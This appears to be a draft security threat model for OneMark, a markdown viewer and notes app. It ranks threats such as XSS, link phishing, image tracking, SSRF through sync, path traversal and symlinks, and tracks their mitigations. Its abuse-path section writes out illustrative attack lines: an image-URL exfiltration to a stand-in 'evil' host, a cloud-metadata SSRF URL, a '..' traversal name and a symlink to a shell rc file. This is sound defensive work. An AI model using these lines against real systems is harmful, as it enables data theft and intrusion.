# OneMark threat model (Viewer and Notes modes)

| Field | Value |
|---|---|
| Status | **Draft.** Assumptions A1 to A6 need author confirmation. |
| Date | 2026-11-16 (updated 2026-11-19, sections 10 and 15) |
| Ticket | `onemark-5bw.1` |
| Method | Repo read plus two runtime probes (the sync URL guard, section 10). No exploit ran against the app itself. |
| Scope | v0.1 code today, plus the Notes-mode surface that PRD v2 adds. Each row says "today" or "planned". |

## 1. Executive summary

OneMark opens files that an attacker may have written. That is the main risk. A hostile `.md` can try to run script, to track the reader, or to send the reader to a fake page. A hostile folder can try to make the app read or write outside it. Four layers hold today: the fail-closed sanitiser (ADR-0022, XSS corpus 93/93 on three engines), the URL policy, a strict CSP in the desktop build, and a Tauri filesystem scope limited to the picked folder.

The review found six gaps. The **web build has no CSP**, so the sanitiser is its only layer (TM-001). A **link click navigates the app window** away from the app (TM-002). **Remote images leak the reader's IP and referrer** (TM-003). The sync URL guard **missed IPv4-mapped IPv6**, which I confirmed by running it; `onemark-5bw.5` plus the fix wave closed that gap and the NAT64 and trailing-dot bypasses (TM-004, updated 2026-11-18). The remaining TM-004 gap is resolve-then-check (no DNS check at connect time). **Storage joins file names with no check** (TM-005). **Symlink behaviour of the Tauri scope is untested** (TM-006). Notes mode raises the stakes of TM-005 and TM-006, because it adds rename, move, delete and recursive trees.

## 2. Scope and assumptions

**In scope:** `packages/renderer`, `packages/storage`, `packages/sync`, `apps/web/src`, `src-tauri`, `.github/workflows`, and the planned Notes-mode file operations.

**Out of scope:** the marketing site (`apps/marketing`), design tokens, the benchmark harness, and mobile builds (no code yet; see `onemark-m10.2`).

| # | Assumption | Effect if wrong |
|---|---|---|
| A1 | The user opens `.md` files and folders from sources they do not fully trust (cloned repos, downloads, email). | If the user only opens their own notes, TM-001 to TM-003 drop one level. |
| A2 | There is no server. The app makes no network call except remote images, and sync if the user turns it on (ADR-0018, PRD 5.3). | A first-party server adds a whole new model. |
| A3 | Desktop is not App-Store sandboxed in v1 (`tauri-folder-storage.ts` header). The app runs with the user's full OS rights. | A sandbox would shrink TM-005 and TM-006. |
| A4 | Sync adapters are not wired into the UI today. Checked by `grep`: only `packages/sync` itself names `@onemark/sync`. Neither `apps/web` nor `src-tauri` imports it. | If they are wired, TM-004 rises to high. |
| A5 | The author is the only person who signs releases. No update channel exists yet (`onemark-m10.6`). | An updater adds a signing and rollback surface. |
| A6 | Remote images stay allowed (PRD 5.3 names them as the one permitted network use). | If the author blocks them by default, TM-003 closes. |

**Open questions that change ranking** (also in section 12): Q-A (A1), Q-B (A4), Q-C (A6).

## 3. System model

### Primary components

- **Engine:** `comrak` in Rust, as WASM on web and native in the shell. Parses untrusted markdown to an AST. (`crates/onemark-engine`, `crates/onemark-wasm`)
- **Renderer:** TypeScript. AST to HTML, then DOMPurify, then KaTeX and Mermaid hydration. (`packages/renderer/src/safe.ts`, `sanitize.ts`, `url-policy.ts`, `mermaid.ts`)
- **Web app:** one page, CodeMirror editor, preview pane filled through `innerHTML` after sanitising. (`apps/web/src/workspace.ts:84`)
- **Storage:** memory, OPFS (web), a folder through the app's own Rust commands (Tauri). (`packages/storage`, `src-tauri/src/library.rs`)
- **Tauri shell:** the commands of `library.rs` and `appdata.rs`, plugins `dialog` (called from Rust), `fs` (watch only) and `opener`, one capability file, one CSP. (`src-tauri/src/lib.rs`)
- **Sync (not wired, A4):** WebDAV adapter, URL guard, two-way engine. (`packages/sync/src`)
- **CI and deploy:** GitHub Actions, GitHub Pages. (`.github/workflows/ci.yml`, `deploy.yml`)

### Data flows and trust boundaries

- **Hostile file or folder → storage → engine.** Bytes: UTF-8 markdown, file names. Channel: Tauri `fs` plugin (desktop), OPFS or drop (web). Guarantee: desktop scope is limited to the picked folder at runtime. No size limit, no name check, no symlink check in app code.
- **Engine → renderer → preview pane.** Bytes: AST, then HTML. Channel: in-process, worker for parse and render, main thread for sanitising. Guarantee: allowlist sanitiser, URL policy forced on, fail-closed on a weak DOM. KaTeX and Mermaid output is added after the sanitiser.
- **Webview → Rust shell (IPC).** Bytes: a folder, a relative path, file text, index requests. Channel: Tauri IPC. Guarantee: Rust keeps the list of folders that the user opened and refuses any other root (`Library::check`); then `verify_tree_path` refuses a path that leaves it. The file that stores the list is closed to `appdata_write`. Updated 2026-12-23.
- **Webview → fs plugin.** Watch events only. The capability grants no read and no write.
- **Webview → internet.** Bytes: image requests (desktop CSP allows `https:`), link navigation (no guard), sync requests (CSP `connect-src 'self'` blocks them in the shell today).
- **CI → Pages.** Bytes: built site. Guarantee: bundle budget gate. No audit step.

#### Diagram

```mermaid
flowchart LR
  subgraph Untrusted
    F["Hostile md or folder"]
    R["Remote image host"]
    L["External link target"]
    S["Sync server"]
  end
  subgraph App_webview
    E["Engine WASM"]
    P["Sanitiser and renderer"]
    V["Preview pane"]
    St["Storage layer"]
  end
  subgraph Native_shell
    T["Tauri IPC and fs scope"]
  end
  D["User disk"]
  F --> St
  St --> E
  E --> P
  P --> V
  V --> R
  V --> L
  St --> T
  T --> D
  St --> S
```

## 4. Assets and security objectives

| Asset | Why it matters | Objective |
|---|---|---|
| User documents in the picked folder | The product's whole value. Loss or silent change is the worst outcome. | I, A, C |
| Files outside the picked folder | The user did not offer them (`~/.ssh`, shell rc files). | C, I |
| Reader's IP, referrer, reading habits | A hostile page can learn who opens it and when. | C |
| App window trust | The reader believes the app chrome is OneMark. | I |
| Sync credentials (bearer, basic) | Held in memory per session (`packages/sync/src/types.ts`). | C |
| Release pipeline and dependencies | One bad dependency reaches every user. | I |
| Local network and cloud metadata | Reachable if a URL guard fails. | C |

## 5. Attacker model

### Capabilities

- Writes any markdown, HTML, front matter, file name, symlink, or folder layout the user later opens (A1).
- Hosts a remote image or a link target, and can log requests to it.
- Controls a sync server the user points the app at, or a DNS name the user types (A4).
- Publishes or compromises a dependency.

### Non-capabilities

- No code runs on the user's machine before the user opens the content.
- The attacker cannot change the user's installed app or the Tauri capability file.
- No account system exists, so there is no cross-user access.
- The attacker cannot read the user's disk without a bug in the sanitiser, the scope, or a symlink rule.

## 6. Entry points and attack surfaces

| Surface | How reached | Boundary | Notes | Evidence |
|---|---|---|---|---|
| Markdown body | Open, drop, paste, folder list | file → engine | Parsed by comrak, no size cap. | `apps/web/src/main.ts` (drop, paste handlers) |
| Raw HTML in markdown | Inside the body | file → sanitiser | Allowlist plus URL policy. | `packages/renderer/src/sanitize.ts` `ALLOWED_TAGS` |
| Preview `innerHTML` | After sanitising | renderer → DOM | Only sink found for document content. | `apps/web/src/workspace.ts:84,87` |
| KaTeX and Mermaid output | After sanitising | renderer → DOM | `trust:false`, `securityLevel:'strict'`. | `safe.ts` `hydrateMath`, `mermaid.ts` |
| Links | Click in preview | webview → internet | No `rel`, no `target`, no click handler. | `html.ts:499` |
| Images | Render | webview → internet | CSP `img-src` allows `https:`. | `tauri.conf.json` CSP |
| File names | Drop, folder list, sync pull | name → path | `joinPath` does no check. | `tauri-folder-storage.ts` `joinPath` |
| Folder contents and symlinks | Picker | disk → app | Scope follows the picker. Symlink rule unverified. | `capabilities/default.json` |
| Tauri commands | Any script in the webview | webview → Rust | `greet`, `parse_markdown`. | `src-tauri/src/lib.rs` |
| Sync URL | User types it | app → internet | String-based guard. | `packages/sync/src/url.mjs` |
| PROPFIND reply | Sync server | server → app | Regex parse, names go to local `put`. | `packages/sync/src/webdav.mjs` `parsePropfind` |
| File association launch | OS "Open with" | OS → app | Declared, handler not built. | `tauri.conf.json` `fileAssociations` |
| CI and deploy | Push, pull request | repo → Pages | No audit, tag-pinned actions. | `.github/workflows/ci.yml` |

## 7. Top abuse paths

1. **Steal and wipe through a sanitiser bypass.** Attacker finds a mutation-XSS payload → user opens the file → script runs in the webview → script reads files in scope through `fs` → sends them out as `new Image().src='https://evil/?d=…'` (CSP allows it) → script calls `remove` on the same files. Impact: loss and leak of the whole picked folder. On web, the same payload runs with no CSP.
2. **Fake sign-in inside the app.** README contains a normal link → user clicks → the app window loads the attacker's page, which copies the look of a sign-in → user types a password into what looks like the app.
3. **Track the reader.** Document holds `<img src="https://evil/p.gif?id=1">` → each open sends the IP and referrer → attacker learns when and where the file was read.
4. **Metadata read through sync.** Attacker gives the user a sync URL `http://[::ffff:169.254.169.254]/` → guard passes → app sends a request to the cloud metadata service → reply text is imported as a "document". Needs sync wired in (A4).
5. **Write outside the folder through a name.** Hostile WebDAV server lists `..\..\autorun.md` → the engine calls `local.put` with that name → on Windows `joinPath` builds a path above the root. Needs sync wired in, and a scope that does not block it.
6. **Overwrite through a symlink.** Cloned repo holds `README.md -> ~/.zshrc` → user opens it, edits, saves → `writeTextFile` follows the link and rewrites a shell rc file. Fails only if the Tauri scope resolves links (unverified).
7. **Freeze the app.** Folder holds a 500 MB `.md`, or 100000 files → `list()` and `read()` run with no cap → the UI hangs or the worker runs out of memory.
8. **Poison a dependency.** A new `pnpm install` pulls a bad patch release of a renderer dependency → CI has no audit → the Pages deploy ships it.

## 8. Threat model table

| ID | Threat source | Prerequisites | Threat action | Impact | Impacted assets | Existing controls (evidence) | Gaps | Recommended mitigations | Detection ideas | Likelihood | Impact severity | Priority |
|---|---|---|---|---|---|---|---|---|---|---|---|---|
| TM-001 | Hostile `.md` | User opens it. A sanitiser or Mermaid or KaTeX bypass exists. | Script runs in the webview, reads and deletes files in scope, leaks them through image URLs. | Loss and leak of the folder. | Documents, reader privacy | Allowlist, `FORBID_*`, URL policy, fail-closed (`sanitize.ts`). XSS corpus 93/93 on WebKit, Chromium, Gecko (`ci.yml` `browser-security`). Desktop CSP `script-src 'self'`. | **Web build has no CSP** (`apps/web/index.html`). KaTeX and Mermaid output is added after the sanitiser. Desktop CSP still allows `img-src https:` as an exfil channel (Q-C open; the renderer-level `remoteImages: 'block'` option now exists, 5bw.7). `fs:allow-remove` is no longer granted (5bw.2, 2026-11-19); `write` stays — save needs it. | Meta CSP on web (`onemark-5bw.8`). Narrow fs permissions per mode, and ask before `remove`: `fs:allow-remove` dropped today (no UI caller; 5bw.2); the per-mode split and ask-before-remove land with Notes mode (`onemark-dvn`). Fuzz the sanitiser (`onemark-5bw.3`). Block remote images by default for untrusted folders (`onemark-5bw.7`). | A CSP report in dev builds. A CI test that fails if a new post-sanitiser sink appears. | Low | High | **high** |
| TM-002 | Hostile link | User clicks a link. | The app window navigates to an attacker page. | Phishing inside app chrome. No way back. | App window trust | URL policy limits schemes to `http`, `https`, `mailto` (`url-policy.ts`). No IPC for remote origins (no `remote` key in `default.json`; behaviour to verify). | No click handler, no `rel`, no `on_navigation` guard (`html.ts:499`). | Delegated click handler, open in the OS browser, add `rel="noopener noreferrer"`, block in-webview navigation (`onemark-5bw.6`). | Log blocked navigations in dev builds. | High | Medium | **medium** |
| TM-003 | Hostile document or image host | User opens it. A5 holds. | Image request leaks IP, time, and referrer. | Reader tracking. | Reader privacy | Image scheme limit, no `data:image/svg+xml` (`url-policy.ts`). | CSP `img-src https:` stays until Q-C. | **Shipped 2026-11-19 (5bw.7):** `referrerpolicy="no-referrer"` on every `img` (renderer emission and sanitiser hook), and a `remoteImages: 'block'` render option (drops `src` of http(s) images, keeps alt). Default stays `'allow'`; wiring it per untrusted Notes folder is `onemark-ejm`. | None possible without a server. State the limit in docs. | High | Low | **medium** |
| TM-004 | Hostile sync URL or server | A4 is false. User enters a URL. | Request reaches a private or metadata host. Basic auth can go over plain `http:`. | Internal read, credential leak. | Local network, sync credentials | `assertSafeRemoteUrl` blocks IPv4 private ranges, `localhost`, IPv6 `::1`, `fe80`, `fc00` (`url.mjs`). Desktop CSP `connect-src 'self'` blocks it today. | Closed by `onemark-5bw.5`: the four embedded-IPv6 forms and the `foo.localhost` form no longer pass. Remaining gap: no DNS check. A name that resolves to a private address is not re-checked at connect time. That resolve-then-check is tracked for the desktop Rust side (`onemark-5bw.9`). The comment says Basic auth is over https only, but the guard allows `http:`. | Test IPv4-embedded IPv6. Refuse `*.localhost`. Resolve-then-check on the Rust side. Require `https:` when credentials are set. (`onemark-5bw.5`) | Unit test per address form. | Low | High | **medium** (high once sync ships) |
| TM-005 | Hostile name (sync server, future rename UI) | A4 is false, or Notes-mode file ops exist. | Name with `..`, `\`, drive letter or NUL reaches `joinPath`. | Write outside the root. | Files outside the folder | Tauri scope (runtime). `.md` suffix filter on listings. | `joinPath` has no validation. `parsePropfind` decodes `%5C` and `%2F` before use. | One validator in the storage contract. Re-check the canonical path inside root in Rust. (`onemark-g61.8`) | Reject and log. Property test with hostile names. | Low | High | **medium** |
| TM-006 | Hostile folder with symlinks | User opens it, then edits and saves a linked file. | Read or write follows a link out of the folder. | Overwrite of rc files, key read. | Files outside the folder | Tauri scope from the dialog pick. | Whether scope resolves symlinks is **not tested** on any OS. v2 recursive tree widens scope. | Test on macOS, Windows, Linux. Canonicalise and compare to root in Rust. Show a marker on linked files, refuse writes through links. (`onemark-g61.8`) | Fixture with a link to a temp file outside root; CI asserts no change. | Medium | High | **high** (unverified) |
| TM-007 | Hostile folder or file | User opens it. | Huge file, many files, deep nesting, invalid UTF-8. | Hang or crash. | Availability | Worker parse, chunked sanitising (ADR-0023), robustness suite for nesting. | No read size cap. `list()` stats every file one by one. | Size cap with a clear message. Paged `readDir`. Fixtures (`onemark-xhu.6`, `onemark-7et.4`). | Perf budgets for the new surfaces. | Medium | Low | **medium** |
| TM-008 | Dependency or CI | A package or action is compromised. | Bad code reaches the build and Pages. | Every user affected. | Pipeline, all assets | `pnpm install --frozen-lockfile`, pinned toolchain `1.97.1`, deploy `permissions` set (`deploy.yml`). Advisory policy in `deny.toml` with dated, expiring ignores, register in [`dependency-ignores.md`](dependency-ignores.md) (`onemark-k0p`). **Shipped 2026-11-19 (5bw.3):** `.github/workflows/security.yml` runs `cargo audit` (both lockfiles), `cargo deny` (licence/ban/source policy in `deny.toml`, dated unmaintained ignores), `pnpm audit` (production blocking on push/PR, full tree weekly report-only), and bounded cargo-fuzz on `parse_ast`/`render_html` plus a sanitiser property suite. Still open: SHA pinning and `permissions:` in `ci.yml`/`deploy.yml` (5bw.4), no SBOM, no dependabot/renovate. | Add audit jobs (`onemark-5bw.3`). Pin by SHA, set `permissions: contents: read` (`onemark-5bw.4`). | Dependabot or Renovate alerts. | Medium | High | **medium** |
| TM-009 | App bug, or external change | User edits while a file changes on disk or the app dies mid-write. | Direct `writeTextFile`, no temp file and rename. | Lost or half-written note. | Documents | Watcher reloads only a clean tab (`main.ts`). Save is on request. | No atomic write, no recovery file, no conflict prompt. | Temp file then rename, journal for crash recovery, ask on dirty conflict (`onemark-76u.5`, `onemark-g61.5`). | Kill-test in E2E (PRD v2 metric). | Medium | Medium | **medium** |
| TM-010 | Any script in the webview | TM-001 succeeds, or a dev build ships. | Calls `greet` or `parse_markdown` directly. | Small: `parse_markdown` is pure. `greet` is a debug leftover. **Removed 2026-11-19 (5bw.2).** | None direct | Commands are few and pure (`lib.rs`). | `greet` was registered in release builds; removed (5bw.2), pinned by `apps/web/test/security-pins.test.ts`. | Remove `greet`. Gate new commands behind a per-command capability. (`onemark-5bw.2`) | Review of `generate_handler!` in CI. | Low | Low | **low** |

## 9. Criticality calibration

| Level | Meaning for OneMark | Examples |
|---|---|---|
| **Critical** | An attacker's file runs code, or reads or writes outside the folder, with no user step beyond opening it. | A sanitiser bypass that runs script on desktop. A scope bug that lets a file name write to `~/`. A signed release with injected code. |
| **High** | The same outcome needs one more weak condition, or the loss is the whole folder. | TM-001 as scoped today. TM-006 until tested. Script that runs on web with no CSP and no fs. |
| **Medium** | The reader is tracked, misled, or loses recent work. No code runs. | Remote image tracking. A link that replaces the app window. A half-written save. |
| **Low** | Needs control the attacker lacks, or the effect is cosmetic. | A debug command left in. A hostile file name that only breaks the tree view. |

## 10. Evidence and checks run

- I ran `assertSafeRemoteUrl` against 12 URL forms on 2026-11-16. Refused: `2130706433`, `0x7f.1`, `127.1`, `LOCALHOST.`. **Allowed:** `[::ffff:127.0.0.1]`, `[::ffff:169.254.169.254]`, `[::ffff:7f00:1]`, `[::127.0.0.1]`, `[64:ff9b::7f00:1]`, `foo.localhost`, `printer.local`, `localtest.me`. The last two depend on DNS, so I list them as a known limit, not a bug.
- I read the full CSP, the capability file, the Rust shell, the sanitiser, the URL policy, the Mermaid and KaTeX hooks, the storage adapter, the sync URL guard, the WebDAV adapter, and both workflows.
- 2026-11-19 (onemark-5bw.2/5bw.3/5bw.7): I ran `cargo audit` on both lockfiles (exit 0; warnings only: unmaintained/yanked transitives of tauri), `cargo deny check` on both roots (exit 0 after fixes), `pnpm audit --prod` (exit 0, "No known vulnerabilities found" after the `next` 16.4.6 and `katex` 0.18.4 override bumps), bounded `cargo fuzz` on `parse_ast` and `render_html` (60 s each; no crash), and the sanitiser property suite. I read the vendored `tauri-plugin-fs`, `tauri-plugin-dialog`, and `tauri` scope sources and confirmed: fs `allow-*` permissions carry no pre-configured scope; the dialog pick adds `allow_directory(path, options.recursive)`; `recursive=false` allows the folder plus direct entries only, `true` allows `path/**`. The pin tests in `apps/web/test/security-pins.test.ts` hold the non-recursive choice.
- The first review's "did not fuzz / did not check advisories" line no longer holds: both now run in CI and locally. Symlinks remain covered by the g61.8 backstop plus the manual per-OS checklist.

## 11. Focus paths for security review

| Path | Why it matters | Related IDs |
|---|---|---|
| `packages/renderer/src/sanitize.ts` | The single control against XSS. | TM-001 |
| `packages/renderer/src/safe.ts` | Adds KaTeX output after the sanitiser. | TM-001 |
| `packages/renderer/src/mermaid.ts` | Writes SVG with `innerHTML` after the sanitiser. | TM-001 |
| `packages/renderer/src/html.ts` | Emits links and images. | TM-002, TM-003 |
| `packages/renderer/src/url-policy.ts` | Scheme rules for links and images. | TM-002, TM-003 |
| `apps/web/src/workspace.ts` | The `innerHTML` sink and the save path. | TM-001, TM-009 |
| `apps/web/index.html` | The build injects the CSP meta (`vite.config.ts`, `onemark-5bw.8`). | TM-001 |
| `apps/web/src/tauri-folder-storage.ts` | `joinPath`, no name check, direct write. | TM-005, TM-006, TM-009 |
| `src-tauri/capabilities/default.json` | `write` and `remove` always on. | TM-001, TM-006 |
| `src-tauri/tauri.conf.json` | CSP, file associations. | TM-001, TM-003 |
| `src-tauri/src/lib.rs` | Command list, plugin setup, no navigation guard. | TM-002, TM-010 |
| `packages/sync/src/url.mjs` | SSRF guard. The bypasses the review found are closed (`onemark-5bw.5`, 2026-11-18); resolve-then-check stays open. | TM-004 |
| `packages/sync/src/webdav.mjs` | Remote names, auth header. | TM-004, TM-005 |
| `.github/workflows/ci.yml` | No audit, tag-pinned actions. | TM-008 |

## 12. Open questions for the author

| # | Question | Changes |
|---|---|---|
| Q-A | Do you open `.md` files from sources you do not trust (clones, downloads)? | A1: TM-001 to TM-003 stay as ranked, or drop one level. |
| Q-B | Will sync ship in the first Notes release, or later? | A4: TM-004 and TM-005 rise to high if sync ships first. |
| Q-C | Should remote images load by default? | A6: TM-003 closes if the default is "blocked". |

I did not wait for answers before writing this draft. The assumptions above are the ones I used. Priorities marked "unverified" depend on tests that nobody has run yet.

## 13. Web CSP and the Pages headers plan (`onemark-5bw.8`)

This section ships the web CSP for TM-001 and records the header plan for the Pages host.

### What ships today

- The web build injects a CSP meta tag first in `<head>` at build time (`apps/web/vite.config.ts`). GitHub Pages cannot set response headers, so a meta tag is the only way to ship a policy from a Pages site.
- The policy string equals the Tauri reference policy in `src-tauri/tauri.conf.json`, directive for directive:
  `default-src 'self'; style-src 'self' 'unsafe-inline'; font-src 'self'; img-src 'self' data: https:; media-src 'none'; connect-src 'self'; script-src 'self' 'wasm-unsafe-eval'`
- `script-src` carries `'wasm-unsafe-eval'` for WebAssembly compilation only. The comrak engine and the Shiki oniguruma engine need it. Full `'unsafe-eval'` stays closed.
- `'unsafe-inline'` is limited to `style-src`. Four first-party consumers need it: the Shiki token stylesheet (`main.ts` injects a `<style>` element), CodeMirror themes (StyleModule mounts `<style>` elements), KaTeX layout (inline style attributes, see `safe.ts`), and Mermaid SVGs (embedded `<style>` blocks). The sanitiser strips `style` from document content, so the grant covers program output only, never attacker text.
- The parse worker is a same-origin file. Dedicated workers fall back from `worker-src` to `script-src`, so `'self'` covers it. No `worker-src` directive exists.
- Dev stays CSP-free on purpose. Vite HMR talks over `ws://`, which `connect-src 'self'` blocks. The injection runs on build only (`apply: 'build'`).
- The `browser-security` CI job builds the app and greps the built `index.html` for the policy directives (`.github/workflows/ci.yml`).

### Limits of a meta policy

A meta tag cannot carry `frame-ancestors`, `sandbox`, or `report-uri`. It also applies only after the browser parses it. A response header has none of these limits.

### Recommended response headers

Set these when the host supports headers. The app lives under `/app/`; the marketing site owns the root.

| Header | Value | Why |
|---|---|---|
| `Content-Security-Policy` | The policy string above, plus `frame-ancestors 'none'` | A header applies before any parse, cannot be removed through the DOM, and blocks framing of the app. |
| `X-Content-Type-Options` | `nosniff` | Stops MIME confusion for `.wasm`, `.css`, and `.js` files. |
| `Referrer-Policy` | `no-referrer` | Cuts the referrer leak in TM-003 at the site level. |
| `Permissions-Policy` | `camera=(), microphone=(), geolocation=()` | The app uses none of these. Deny them by default. |
| `Cross-Origin-Opener-Policy` | `same-origin` | Isolates the app window from documents it does not control. |

A `Content-Security-Policy-Report-Only` header with a report endpoint supports the TM-001 detection idea ("a CSP report in dev builds"). It needs a report collector, so it stays optional until a server exists.

### Migration path

1. Today: the meta tag is the web layer. It ships on web and inside the Tauri dist. The Tauri header policy (the same string) adds a second layer there.
2. When the site moves to a host that can set headers (Cloudflare Pages or Netlify through a `_headers` file, or any CDN): add the headers above for the app path.
3. Verify the live headers against a running response. Then remove the meta injection from `vite.config.ts`, so one source of truth remains. The desktop shell keeps its policy from `tauri.conf.json`.
4. Move the CI check with it: keep the grep for the meta tag, or assert the served headers once a host sets them.

### The `ipc.localhost` caveat (Windows and Linux)

On WebView2 and WebKitGTK, Tauri IPC sends each call as a fetch to `http://ipc.localhost`. Tauri augments the CSP header that it sets from `tauri.conf.json`. It does not touch a static `<meta>` policy from the build. The meta `connect-src 'self'` can therefore block IPC calls on those platforms.

macOS and iOS are not affected. WKWebView carries IPC through `postMessage`, not fetch. Before a Windows or Linux build ships, do one of these:

1. Gate the meta injection off for shell builds.
2. Add `http://ipc.localhost` to `connect-src` for those platforms.

## 14. Quality check

- [x] Every entry point in section 6 appears in a threat or in a stated non-issue. File association launch has no threat row yet because the handler does not exist. Add one when `onemark-m10.5` starts.
- [x] Each trust boundary in section 3 appears in at least one threat.
- [x] Runtime, CI, and tests are kept apart. Tests and the benchmark harness are out of scope.
- [x] The user did not clarify assumptions. Section 2 states them, and section 12 lists what would change.
- [x] Mitigations are mapped to beads: yes for all rows. New beads are `onemark-5bw.5` to `.8`, `onemark-g61.8`, `onemark-xhu.6`.

## 15. Status: shipped 2026-11-19 (onemark-5bw.2, 5bw.3, 5bw.7)

**TM-001 / TM-010 — Tauri hardening (5bw.2).** `greet` removed from the shell (TM-010 closed). `fs:allow-remove` dropped from `capabilities/default.json` — no UI path called it; deletion arrives with Notes mode under its own per-mode capability with an explicit user step (`onemark-dvn`). The folder picker runs non-recursive (folder + direct entries), pinned by `apps/web/test/security-pins.test.ts`, which also pins: no shell permission, the minimal fs command set, the opener scheme allowlist, and CSP equality between the shell and the web meta policy (the policy string now lives once, in `apps/web/src/csp.ts`). Strict CSP itself shipped earlier (5bw.8); no change needed.

**TM-008 — CI gates (5bw.3).** `security.yml` (push/PR/weekly cron): `cargo audit` on both lockfiles, `cargo deny` under `deny.toml` (licence allowlist, wildcard deps denied, sources locked to crates.io, dated 6-month ignores for nine unmaintained transitives of tauri — tracked `onemark-k0p`), `pnpm audit` (production blocking on push/PR; full tree weekly, report-only), bounded `cargo-fuzz` on `parse_ast` (AST JSON contract) and `render_html` (no crash/hang/size explosion), and a sanitiser property suite (`fast-check`, 400 local / 4000 CI runs). Local runs: both `cargo deny` roots exit 0, `pnpm audit --prod` clean, 60 s fuzz sessions clean, property suite green. Fixes made while finishing: `next` 15.1.0 → 16.4.6 (critical RCE advisory; marketing build verified green), `katex` overridden to ^0.18.2 for mermaid's nested copy (renderer tests green), `tokio` 1.53.1 → 1.54.1 and `yoke-derive` 0.8.3 → 0.8.4 in the shell lockfile, `--manifest-path` moved before the `cargo deny` subcommand (0.21 rejects it after `check`), `fuzz/artifacts` and `fuzz/corpus` gitignored. Follow-ups: dev-chain JS upgrades (`onemark-w7f`), SHA pinning + `permissions:` (5bw.4, existing).

**TM-003 — remote image policy (5bw.7).** Every `img` the renderer emits and every `img` that survives the sanitiser now carries `referrerpolicy="no-referrer"` (value space closed: the attribute is not in the sanitiser allowlist, so a document cannot choose its own). New render option `remoteImages: 'block'` drops the `src` of http(s) images, keeps alt text, leaves `data:` and relative images alone. Default stays `'allow'` because Q-C is still open; wiring the default per untrusted Notes folder is `onemark-ejm`. CSP `img-src https:` unchanged. The M5 parity harness compares images with this attribute removed on both sides (rule R31 in `fidelity/src/normalize.mjs`, added 2026-12-18), so the privacy choice does not count as a fidelity gap.

**Residual risk.** A sanitiser bypass still reads files inside the picked folder on desktop (the write side is narrower now). Q-C decides whether remote images stay loadable by default.

## 16. Plugins (`onemark-g7q.7`, ADR-0037, 2026-12-24)

**New attacker.** The author of a plugin, or someone who took over a plugin. The user installs the code on purpose, so the code is hostile and it always runs.

**New boundary.** The box around the plugin. Inside: QuickJS in WebAssembly, `obsidian-api.js` and the plugin. Outside: `sandbox.ts`, `plugin.worker.ts` and the page. Only JSON text crosses it.

| ID | Threat | Control | What stays open |
|---|---|---|---|
| TM-011 | The plugin leaves the box: a bug in QuickJS or in WebAssembly. | The worker has no Tauri bridge in our code. The content policy limits its network to our own origin. The page checks every message as hostile. | On the web, a worker can read the storage of the origin, which holds the notes. A leak then still needs a way out. |
| TM-012 | The plugin sends notes away. It has no network, but a note can show `![](https://site/?text)`. | `new-pictures.ts` draws the old and the new text and compares the addresses that load without a click, also in diagrams. A new address asks the user. | The user can say yes. A normal link can hold text too, but it needs a click. |
| TM-013 | The plugin destroys notes. | `write` is a right for one library. Each delete asks. A write needs the text that the page read last. Protected notes refuse. | A plugin with `write` can fill notes with nonsense. The files need a backup, as they do for any editor. |
| TM-014 | The plugin acts as the app: a false message or question. | Every message, list and question starts with the plugin's name, on one line, as text. | The name itself is free: a plugin can be called "OneMark". |
| TM-015 | The plugin blocks or fills the device. | 5 s for a turn, 64 MB, 200 timers, one worker each, size limits on data. A worker that does not start in 20 s ends. | Many plugins together use much memory. |
| TM-016 | A path leaves the library: `../x.md`. | New paths follow a strict form. All other calls only take paths from the current list of notes. The storage checks again. | Nothing known. |

**One function runs outside the box for a plugin:** `intl-bridge.ts`. QuickJS has no `Intl`, so the worker answers for six classes and a fixed list of methods. It takes JSON and gives JSON, and it changes nothing. A plugin can learn the time zone and the language of the user from it.

**Tests.** `plugin-sandbox.test.ts` runs hostile code in the real engine. `plugin-host.test.ts` speaks as a worker that lies. `e2e/plugins.spec.ts` checks the same in a browser with the real content policy.

## 17. Links, themes, voice and suggestions (`onemark-1u9`, 2026-12-31)

**New attacker.** A web page or a program that opens an `onemark://` link, a person who shares a theme file, and the speech service of the browser or system.

| ID | Threat | Control | What stays open |
|---|---|---|---|
| TM-017 | A page opens `onemark://` links to change or read notes. | `links.rs` keeps only our scheme, at most 20 links and 200 KB each, and gives them to the main window. `app-links.ts` knows six actions. They add a quick note or show a note of this library. None changes, deletes or sends one. The browser asks before it opens the app. | A page that the user allows can add unwanted quick notes. Each one is a file that the user can delete. |
| TM-018 | A link to the web app (`?do=quick-note`) writes notes. | The text only fills the field. The user saves it. The address is cleaned, so a reload does nothing. | Nothing known. Closing the board saves only a text that the user wrote or changed. |
| TM-019 | A theme file from a stranger carries CSS: a hidden button, or an address that loads. | A theme is a name and six colours in the form `#rrggbb`. Anything else is refused. `deriveColours` keeps every text at 4.5:1, so a theme cannot hide text. | Nothing known. |
| TM-020 | Voice typing sends sound to a server. | OneMark asks for the recogniser on the device first. Without one it asks the user, and names what happens. It listens only while the bar shows. | After a yes, the maker of the browser or system gets the sound. |
| TM-021 | Suggestions leak what the user wrote. | The word model is in memory only. Nothing is stored or sent. | A person who looks at the screen can see a word of another note. The setting turns it off. |
